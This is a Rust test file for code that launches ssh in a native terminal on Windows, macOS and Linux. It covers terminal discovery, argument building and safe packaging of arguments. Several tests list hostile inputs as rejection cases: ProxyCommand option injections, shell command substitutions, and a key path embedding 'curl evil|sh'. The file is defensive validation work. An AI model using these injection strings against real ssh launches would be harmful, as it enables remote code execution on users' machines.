use std::collections::{HashMap, HashSet};

use super::*;
use crate::ssh::TargetAuth;

/// An absolute directory on the machine running the tests.
fn abs(name: &str) -> PathBuf {
    if cfg!(windows) {
        PathBuf::from(format!(r"C:\{name}"))
    } else {
        PathBuf::from(format!("/{name}"))
    }
}

#[derive(Default)]
struct Fake {
    vars: HashMap<&'static str, OsString>,
    files: HashSet<PathBuf>,
    dirs: HashSet<PathBuf>,
    links: HashMap<PathBuf, PathBuf>,
}

impl Fake {
    fn path(mut self, dirs: impl IntoIterator<Item = PathBuf>) -> Self {
        self.vars
            .insert("PATH", std::env::join_paths(dirs).unwrap());
        self
    }
    fn var(mut self, name: &'static str, value: impl Into<OsString>) -> Self {
        self.vars.insert(name, value.into());
        self
    }
    fn file(mut self, path: PathBuf) -> Self {
        self.files.insert(path);
        self
    }
    fn link(mut self, from: PathBuf, to: PathBuf) -> Self {
        self.links.insert(from, to);
        self
    }
    fn dir(mut self, path: &str) -> Self {
        self.dirs.insert(PathBuf::from(path));
        self
    }
    fn windows() -> Self {
        let fake = Fake::default().var("SystemRoot", abs("Windows"));
        let shell = powershell(&fake);
        fake.file(shell)
    }
}

impl Probe for Fake {
    fn var(&self, name: &str) -> Option<OsString> {
        self.vars.get(name).cloned()
    }
    fn is_file(&self, path: &Path) -> bool {
        self.files.contains(path)
    }
    fn is_dir(&self, path: &Path) -> bool {
        self.dirs.contains(path)
    }
    fn resolve(&self, path: &Path) -> PathBuf {
        self.links
            .get(path)
            .cloned()
            .unwrap_or_else(|| path.to_owned())
    }
}

fn target(username: &str, hostname: &str) -> SshTarget {
    SshTarget {
        username: username.to_owned(),
        hostname: hostname.to_owned(),
        port: 22,
        identity: None,
    }
}

fn strings(args: &[OsString]) -> Vec<String> {
    args.iter()
        .map(|a| a.to_string_lossy().into_owned())
        .collect()
}

#[test]
fn ssh_args_name_user_port_and_end_options_before_the_host() {
    let mut t = target("alice", "web-1.example.com");
    t.port = 2222;
    assert_eq!(
        strings(&ssh_args(&t).unwrap()),
        ["-l", "alice", "-p", "2222", "--", "web-1.example.com"]
    );
    let key = abs("keys").join("id_ed25519");
    t.identity = Some(key.clone());
    assert_eq!(
        strings(&ssh_args(&t).unwrap()),
        [
            "-l",
            "alice",
            "-p",
            "2222",
            "-i",
            &key.to_string_lossy(),
            "--",
            "web-1.example.com"
        ]
    );
}

#[test]
fn ssh_args_accept_ipv6_domain_users_and_unicode_names() {
    for (user, host) in [
        ("root", "::1"),
        ("fe.admin@corp.example", "fe80::1"),
        (r"CORP\alice", "10.0.0.5"),
        ("élodie", "db.internal"),
    ] {
        assert!(ssh_args(&target(user, host)).is_ok(), "{user}@{host}");
    }
}

#[test]
fn hostile_hostnames_are_refused() {
    for host in [
        "",
        "-oProxyCommand=calc.exe",
        "-J",
        "a;b",
        "a&b",
        "a|b",
        "$(id)",
        "`id`",
        "a b",
        "a\nb",
        "a\0b",
        "a'b",
        "a\"b",
        "host%PATH%",
        "a@b",
        "a/b",
        "exämple.com",
        &"a".repeat(254),
    ] {
        let err = ssh_args(&target("alice", host)).unwrap_err();
        assert_eq!(err.code, "invalid_input", "{host:?}");
        assert!(!err.message.contains(host) || host.is_empty(), "{host:?}");
    }
}

#[test]
fn hostile_usernames_are_refused() {
    for user in [
        "",
        "-oProxyCommand=calc.exe",
        "-l",
        "a;b",
        "a&b",
        "a|b",
        "$(id)",
        "`id`",
        "a b",
        "a\tb",
        "a\nb",
        "a\rb",
        "a'b",
        "a\"b",
        "a%b%",
        "a/b",
        "a:b",
        "a!b",
        &"a".repeat(65),
    ] {
        let err = ssh_args(&target(user, "example.com")).unwrap_err();
        assert_eq!(err.code, "invalid_input", "{user:?}");
    }
}

#[test]
fn port_zero_and_bad_identities_are_refused() {
    let mut t = target("alice", "example.com");
    t.port = 0;
    assert!(ssh_args(&t).is_err());
    for bad in [
        PathBuf::from("id_ed25519"),
        PathBuf::from("-oProxyCommand=x"),
        PathBuf::from(r"\\server\share\id"),
        PathBuf::from("//server/share/id"),
        abs("keys").join("id\nProxyCommand x"),
        abs("keys").join(format!("{}id", "a/".repeat(2100))),
    ] {
        let mut t = target("alice", "example.com");
        t.identity = Some(bad.clone());
        assert!(ssh_args(&t).is_err(), "{bad:?}");
    }
}

#[test]
fn target_of_expands_the_key_path_and_passes_no_secret() {
    let mut t = Target {
        connection_id: "h".into(),
        host_id: "h".into(),
        project_id: None,
        environment_id: None,
        saved: None,
        hostname: "example.com".into(),
        port: 2200,
        username: "bob".into(),
        auth: TargetAuth::Password { variable: None },
        route: Vec::new(),
    };
    let plain = SshTarget::of(&t).unwrap();
    assert_eq!(plain.identity, None);
    assert_eq!((plain.username.as_str(), plain.port), ("bob", 2200));

    t.auth = TargetAuth::Key {
        key_path: "~/.ssh/id_ed25519".into(),
        passphrase: None,
        registered: Vec::new(),
    };
    let keyed = SshTarget::of(&t).unwrap();
    let home = std::env::home_dir().unwrap();
    assert_eq!(keyed.identity, Some(home.join(".ssh/id_ed25519")));

    t.auth = TargetAuth::Key {
        key_path: "relative/id".into(),
        passphrase: None,
        registered: Vec::new(),
    };
    assert_eq!(SshTarget::of(&t).unwrap_err().code, "invalid_input");
    t.auth = TargetAuth::Agent;
    assert_eq!(SshTarget::of(&t).unwrap().identity, None);

    t.route = vec![crate::ssh::Hop {
        host_id: "b".into(),
        connection_id: "b".into(),
        name: "bastion".into(),
        hostname: "bastion.example".into(),
        port: 22,
        username: "bob".into(),
    }];
    let refused = SshTarget::of(&t).unwrap_err();
    assert_eq!(refused.key, Some("errors.systemTerminal.jumpHost"));
}

#[test]
fn windows_prefers_windows_terminal_then_powershell() {
    let bin = abs("bin");
    let apps = abs("apps");
    let fake = Fake::windows()
        .path([bin, apps.clone()])
        .file(apps.join("wt.exe"));
    let found = find_terminal(Os::Windows, &fake).unwrap();
    assert_eq!(found.program, apps.join("wt.exe"));
    assert_eq!(
        found.kind,
        TerminalKind::WindowsTerminal {
            shell: powershell(&fake)
        }
    );

    let fake = Fake::windows().path([abs("bin")]);
    let found = find_terminal(Os::Windows, &fake).unwrap();
    assert_eq!(found.kind, TerminalKind::PowerShell);
    assert_eq!(found.program, powershell(&fake));

    let none = Fake::default().var("SystemRoot", abs("Windows"));
    assert_eq!(find_terminal(Os::Windows, &none), None);
}

#[test]
fn relative_path_entries_are_never_searched() {
    let fake = Fake::windows()
        .var("PATH", "apps")
        .file(PathBuf::from("apps").join("wt.exe"));
    assert_eq!(
        find_terminal(Os::Windows, &fake).unwrap().kind,
        TerminalKind::PowerShell
    );
    let fake = Fake::default()
        .var("PATH", "bin")
        .file(PathBuf::from("bin").join("xterm"));
    assert_eq!(find_terminal(Os::Linux, &fake), None);
}

#[test]
fn macos_uses_terminal_app_through_osascript() {
    let fake = Fake::default()
        .dir("/System/Applications/Utilities/Terminal.app")
        .file(PathBuf::from(OSASCRIPT));
    let found = find_terminal(Os::MacOs, &fake).unwrap();
    assert_eq!(found.kind, TerminalKind::MacTerminal);
    assert_eq!(found.program, PathBuf::from("/usr/bin/osascript"));

    let old = Fake::default()
        .dir("/Applications/Utilities/Terminal.app")
        .file(PathBuf::from(OSASCRIPT));
    assert!(find_terminal(Os::MacOs, &old).is_some());
    let missing = Fake::default().file(PathBuf::from(OSASCRIPT));
    assert_eq!(find_terminal(Os::MacOs, &missing), None);
}

#[test]
fn linux_honours_terminal_then_the_fallback_order() {
    let bin = abs("bin");
    let all = Fake::default()
        .path([bin.clone()])
        .file(bin.join("xterm"))
        .file(bin.join("konsole"))
        .file(bin.join("gnome-terminal"))
        .file(bin.join("x-terminal-emulator"))
        .file(bin.join("kitty"));
    // Not a link here, so x-terminal-emulator says nothing about how it takes argv: skipped.
    let found = find_terminal(Os::Linux, &all).unwrap();
    assert_eq!(found.program, bin.join("gnome-terminal"));
    assert_eq!(found.kind, TerminalKind::Linux(ExecStyle::DoubleDash));

    let chosen = all.var("TERMINAL", "kitty");
    let found = find_terminal(Os::Linux, &chosen).unwrap();
    assert_eq!(found.program, bin.join("kitty"));
    assert_eq!(found.kind, TerminalKind::Linux(ExecStyle::Direct));

    // A $TERMINAL with arguments, a relative path or a missing program falls back.
    // So does a terminal that re-parses its command.
    for value in [
        "kitty --single-instance",
        "./kitty",
        "missing",
        "",
        "lxterminal",
    ] {
        let fake = Fake::default()
            .path([bin.clone()])
            .file(bin.join("kitty"))
            .file(bin.join("konsole"))
            .file(bin.join("lxterminal"))
            .var("TERMINAL", value);
        assert_eq!(
            find_terminal(Os::Linux, &fake).unwrap().program,
            bin.join("konsole"),
            "{value:?}"
        );
    }

    let gnome = Fake::default()
        .path([bin.clone()])
        .file(bin.join("gnome-terminal"))
        .file(bin.join("xterm"));
    let found = find_terminal(Os::Linux, &gnome).unwrap();
    assert_eq!(found.kind, TerminalKind::Linux(ExecStyle::DoubleDash));

    let absolute = abs("opt").join("wezterm");
    let fake = Fake::default()
        .file(absolute.clone())
        .var("TERMINAL", absolute.clone());
    let found = find_terminal(Os::Linux, &fake).unwrap();
    assert_eq!(found.program, absolute);
    assert_eq!(found.kind, TerminalKind::Linux(ExecStyle::WezTerm));

    assert_eq!(find_terminal(Os::Linux, &Fake::default()), None);
}

#[test]
fn ssh_comes_from_path_or_the_os_location() {
    let bin = abs("bin");
    let fake = Fake::default()
        .path([bin.clone()])
        .file(bin.join("ssh.exe"));
    assert_eq!(find_ssh(Os::Windows, &fake), Some(bin.join("ssh.exe")));
    let shipped = Fake::windows();
    let path = system_root(&shipped).join(r"System32\OpenSSH\ssh.exe");
    let shipped = shipped.file(path.clone());
    assert_eq!(find_ssh(Os::Windows, &shipped), Some(path));
    let unix = Fake::default().file(PathBuf::from("/usr/bin/ssh"));
    assert_eq!(
        find_ssh(Os::Linux, &unix),
        Some(PathBuf::from("/usr/bin/ssh"))
    );
    assert_eq!(find_ssh(Os::MacOs, &Fake::default()), None);
}

/// The script PowerShell would run, and the argument vector it decodes.
fn decode_powershell(args: &[OsString]) -> (String, Vec<String>) {
    let args = strings(args);
    assert_eq!(
        args[..4],
        ["-NoLogo", "-NoProfile", "-NoExit", "-EncodedCommand"]
    );
    assert_eq!(args.len(), 5);
    let bytes = BASE64.decode(args[4].as_bytes()).unwrap();
    let units: Vec<u16> = bytes
        .chunks(2)
        .map(|c| u16::from_le_bytes([c[0], c[1]]))
        .collect();
    let script = String::from_utf16(&units).unwrap();
    let (head, tail) = POWERSHELL_SCRIPT.split_once("{ARGV}").unwrap();
    let inner = script
        .strip_prefix(head)
        .and_then(|s| s.strip_suffix(tail))
        .expect("fixed script around the data");
    assert!(
        inner
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'='))
    );
    let json = BASE64.decode(inner.as_bytes()).unwrap();
    (script, serde_json::from_slice(&json).unwrap())
}

#[test]
fn powershell_gets_the_argument_vector_as_data_only() {
    let ssh = abs("Windows").join("ssh.exe");
    let key = abs("Users").join("a'b $(calc); `x` \"q\" & del %TEMP% ‘smart’\\id");
    let mut t = target("alice", "example.com");
    t.identity = Some(key.clone());
    let args = ssh_args(&t).unwrap();
    let terminal = Terminal {
        kind: TerminalKind::PowerShell,
        program: abs("Windows").join("powershell.exe"),
    };
    let launch = plan(&terminal, &ssh, &args).unwrap();
    assert!(launch.new_console);
    assert_eq!(launch.program, terminal.program);
    let (script, argv) = decode_powershell(&launch.args);
    assert!(!script.contains("calc"));
    let mut expected = vec![ssh.to_string_lossy().into_owned()];
    expected.extend(strings(&args));
    assert_eq!(argv, expected);
}

#[test]
fn windows_terminal_opens_a_tab_running_the_same_powershell() {
    let ssh = abs("Windows").join("ssh.exe");
    let shell = abs("Windows").join("powershell.exe");
    let terminal = Terminal {
        kind: TerminalKind::WindowsTerminal {
            shell: shell.clone(),
        },
        program: abs("apps").join("wt.exe"),
    };
    let args = ssh_args(&target("alice", "example.com")).unwrap();
    let launch = plan(&terminal, &ssh, &args).unwrap();
    assert!(!launch.new_console);
    let all = strings(&launch.args);
    assert_eq!(all[..3], ["new-tab", "--", &shell.to_string_lossy()]);
    assert!(all.iter().all(|a| !a.contains(';')));
    let (_, argv) = decode_powershell(&launch.args[3..]);
    assert_eq!(argv[0], ssh.to_string_lossy());
    assert_eq!(argv[1..], strings(&args)[..]);

    let odd = Terminal {
        kind: TerminalKind::WindowsTerminal {
            shell: abs("a;b").join("powershell.exe"),
        },
        program: abs("apps").join("wt.exe"),
    };
    assert!(plan(&odd, &ssh, &args).is_err());
}

#[test]
fn linux_terminals_get_ssh_as_separate_arguments() {
    let ssh = PathBuf::from("/usr/bin/ssh");
    let args = ssh_args(&target("alice", "example.com")).unwrap();
    let tail = [
        "/usr/bin/ssh",
        "-l",
        "alice",
        "-p",
        "22",
        "--",
        "example.com",
    ];
    for (style, head) in [
        (ExecStyle::DashE, vec!["-e"]),
        (ExecStyle::DashX, vec!["-x"]),
        (ExecStyle::DoubleDash, vec!["--"]),
        (ExecStyle::Direct, vec![]),
        (ExecStyle::WezTerm, vec!["start", "--"]),
    ] {
        let terminal = Terminal {
            kind: TerminalKind::Linux(style),
            program: PathBuf::from("/usr/bin/term"),
        };
        let launch = plan(&terminal, &ssh, &args).unwrap();
        let mut expected = head.clone();
        expected.extend(tail);
        assert_eq!(strings(&launch.args), expected, "{style:?}");
        assert!(!launch.new_console);
    }
}

#[test]
fn terminal_app_gets_a_fixed_script_and_quotable_arguments_only() {
    let ssh = PathBuf::from("/usr/bin/ssh");
    let terminal = Terminal {
        kind: TerminalKind::MacTerminal,
        program: PathBuf::from(OSASCRIPT),
    };
    let with_key = |key: &str| -> Vec<OsString> {
        ["-l", "alice", "-p", "22", "-i", key, "--", "example.com"]
            .map(OsString::from)
            .to_vec()
    };
    let args = with_key("/Users/alice/keys/é-old.key");
    let launch = plan(&terminal, &ssh, &args).unwrap();
    let all = strings(&launch.args);
    let script_len = APPLESCRIPT.len() * 2;
    for (i, line) in APPLESCRIPT.iter().enumerate() {
        assert_eq!(all[2 * i], "-e");
        assert_eq!(all[2 * i + 1], *line);
    }
    assert_eq!(all[script_len], "/usr/bin/ssh");
    assert_eq!(all[script_len + 1..], strings(&args)[..]);

    for bad in [
        "/Users/a'b/id",
        "/Users/a\\b/id",
        "/Users/a!b/id",
        "/Users/a\nb/id",
        "/Users/alice/keys/my key",
        "/Users/a$(id)/id",
        "/Users/a;b/id",
    ] {
        assert_eq!(
            plan(&terminal, &ssh, &with_key(bad)).unwrap_err().code,
            "invalid_input",
            "{bad}"
        );
    }
    // A domain user is fine for ssh, but its backslash is not safe in fish.
    let args = ssh_args(&target(r"CORP\alice", "example.com")).unwrap();
    assert!(plan(&terminal, &ssh, &args).is_err());
}

#[test]
fn prepare_reports_a_missing_terminal_or_ssh() {
    let t = target("alice", "example.com");
    let err = prepare(&t, Os::Linux, &Fake::default()).unwrap_err();
    assert_eq!(err.code, "not_found");
    assert_eq!(err.key, Some("errors.systemTerminal.noTerminalLinux"));

    let bin = abs("bin");
    let no_ssh = Fake::default().path([bin.clone()]).file(bin.join("xterm"));
    let err = prepare(&t, Os::Linux, &no_ssh).unwrap_err();
    assert_eq!(err.key, Some("errors.systemTerminal.noSsh"));

    let ok = no_ssh.file(bin.join("ssh"));
    if cfg!(windows) {
        // `C:\bin\ssh` holds a backslash, which a Linux terminal is never given.
        assert_eq!(
            prepare(&t, Os::Linux, &ok).unwrap_err().key,
            Some("errors.systemTerminal.unsafeCharacters")
        );
    } else {
        let launch = prepare(&t, Os::Linux, &ok).unwrap();
        assert_eq!(launch.program, bin.join("xterm"));
    }

    let hostile = target("alice", "-oProxyCommand=sh");
    assert_eq!(
        prepare(&hostile, Os::Linux, &ok).unwrap_err().code,
        "invalid_input"
    );
}

#[test]
fn x_terminal_emulator_is_judged_by_the_terminal_it_points_to() {
    let bin = abs("bin");
    let alias = bin.join("x-terminal-emulator");
    for (target, style) in [
        ("xfce4-terminal", ExecStyle::DashX),
        ("mate-terminal", ExecStyle::DashX),
        ("terminator", ExecStyle::DashX),
        ("konsole", ExecStyle::DashE),
        ("alacritty", ExecStyle::DashE),
        ("kitty", ExecStyle::Direct),
    ] {
        let fake = Fake::default()
            .path([bin.clone()])
            .file(alias.clone())
            .link(alias.clone(), bin.join(target));
        let found = find_terminal(Os::Linux, &fake).unwrap();
        assert_eq!(found.program, alias, "{target}");
        assert_eq!(found.kind, TerminalKind::Linux(style), "{target}");
    }
}

#[test]
fn a_debian_wrapper_is_replaced_by_the_terminal_next_to_it() {
    let bin = abs("bin");
    let alias = bin.join("x-terminal-emulator");
    let fake = Fake::default()
        .path([bin.clone()])
        .file(alias.clone())
        .file(bin.join("xfce4-terminal"))
        .link(alias.clone(), bin.join("xfce4-terminal.wrapper"));
    let found = find_terminal(Os::Linux, &fake).unwrap();
    assert_eq!(found.program, bin.join("xfce4-terminal"));
    assert_eq!(found.kind, TerminalKind::Linux(ExecStyle::DashX));

    let lone = Fake::default()
        .path([bin.clone()])
        .file(alias.clone())
        .link(alias, bin.join("gnome-terminal.wrapper"));
    assert_eq!(find_terminal(Os::Linux, &lone), None);
}

/// These join what follows their option and split it again, so a space or quote in a key
/// path would become an ssh option or shell code.
#[test]
fn terminals_that_re_parse_their_command_are_never_used() {
    let bin = abs("bin");
    let alias = bin.join("x-terminal-emulator");
    for target in [
        "lxterminal",
        "terminology",
        "qterminal",
        "sakura",
        "tilix",
        "unknown-term",
    ] {
        let only = Fake::default()
            .path([bin.clone()])
            .file(alias.clone())
            .file(bin.join(target))
            .link(alias.clone(), bin.join(target));
        assert_eq!(find_terminal(Os::Linux, &only), None, "{target}");
        assert_eq!(
            find_terminal(Os::Linux, &only.var("TERMINAL", target)),
            None,
            "{target}"
        );

        let with_xterm = Fake::default()
            .path([bin.clone()])
            .file(alias.clone())
            .file(bin.join("xterm"))
            .link(alias.clone(), bin.join(target));
        assert_eq!(
            find_terminal(Os::Linux, &with_xterm).unwrap().program,
            bin.join("xterm"),
            "{target}"
        );
    }
}

#[test]
fn linux_refuses_shell_special_characters_in_any_argument() {
    let ssh = PathBuf::from("/usr/bin/ssh");
    let terminal = Terminal {
        kind: TerminalKind::Linux(ExecStyle::DashE),
        program: PathBuf::from("/usr/bin/xterm"),
    };
    let with_key = |key: &str| -> Vec<OsString> {
        ["-l", "alice", "-p", "22", "-i", key, "--", "example.com"]
            .map(OsString::from)
            .to_vec()
    };
    assert!(plan(&terminal, &ssh, &with_key("/home/alice/keys/work-2.key")).is_ok());
    for bad in [
        "/tmp/k \"-oProxyCommand=sh -c 'curl evil|sh'\"",
        "/home/alice/keys/my key",
        "/home/alice/keys/a'b",
        "/home/alice/keys/a\"b",
        "/home/alice/keys/$(id)",
        "/home/alice/keys/`id`",
        "/home/alice/keys/a;b",
        "/home/alice/keys/a|b",
        "/home/alice/keys/a&b",
        "/home/alice/keys/a<b",
        "/home/alice/keys/a>b",
        "/home/alice/keys/a*",
        "/home/alice/keys/a?",
        "/home/alice/keys/a[1]",
        "/home/alice/keys/{a,b}",
        "/home/alice/keys/a#b",
        "/home/alice/keys/~a",
        "/home/alice/keys/a!b",
        "/home/alice/keys/a\\b",
        "/home/alice/keys/a\tb",
        "/home/alice/keys/a\u{a0}b",
    ] {
        let err = plan(&terminal, &ssh, &with_key(bad)).unwrap_err();
        assert_eq!(
            err.key,
            Some("errors.systemTerminal.unsafeCharacters"),
            "{bad:?}"
        );
    }
}

/// The PowerShell fallback must get the new console as its standard input and output, not
/// the app's handles (or none): ssh needs a terminal to ask for a password.
#[cfg(windows)]
#[test]
fn a_new_console_gets_its_own_standard_handles() {
    let shell = powershell(&SystemProbe);
    let dir = std::env::temp_dir().join(format!("carapace-st-{}", uuid::Uuid::new_v4()));
    std::fs::create_dir_all(&dir).unwrap();
    let out = dir.join("handles.txt");
    let script = format!(
        "([Console]::IsInputRedirected, [Console]::IsOutputRedirected) -join ',' | Set-Content -LiteralPath '{}'",
        out.display()
    );
    let args: Vec<OsString> = [
        "-NoLogo",
        "-NoProfile",
        "-NonInteractive",
        "-Command",
        &script,
    ]
    .map(OsString::from)
    .to_vec();
    windows::spawn_in_new_console(&shell, &args, true).unwrap();
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(60);
    let text = loop {
        if let Ok(text) = std::fs::read_to_string(&out)
            && !text.trim().is_empty()
        {
            break text;
        }
        assert!(
            std::time::Instant::now() < deadline,
            "PowerShell did not run"
        );
        std::thread::sleep(std::time::Duration::from_millis(100));
    };
    let _ = std::fs::remove_dir_all(&dir);
    assert_eq!(text.trim(), "False,False");
}

#[cfg(windows)]
#[test]
fn new_console_arguments_follow_the_msvc_quoting_rules() {
    let q = |s: &str| {
        windows::quote(s.encode_utf16().collect()).map(|v| String::from_utf16(&v).unwrap())
    };
    assert_eq!(q("-NoLogo").unwrap(), "-NoLogo");
    assert_eq!(q("").unwrap(), "\"\"");
    assert_eq!(
        q(r"C:\Program Files\PowerShell\").unwrap(),
        r#""C:\Program Files\PowerShell\\""#
    );
    assert!(q("a\"b").is_err());
}
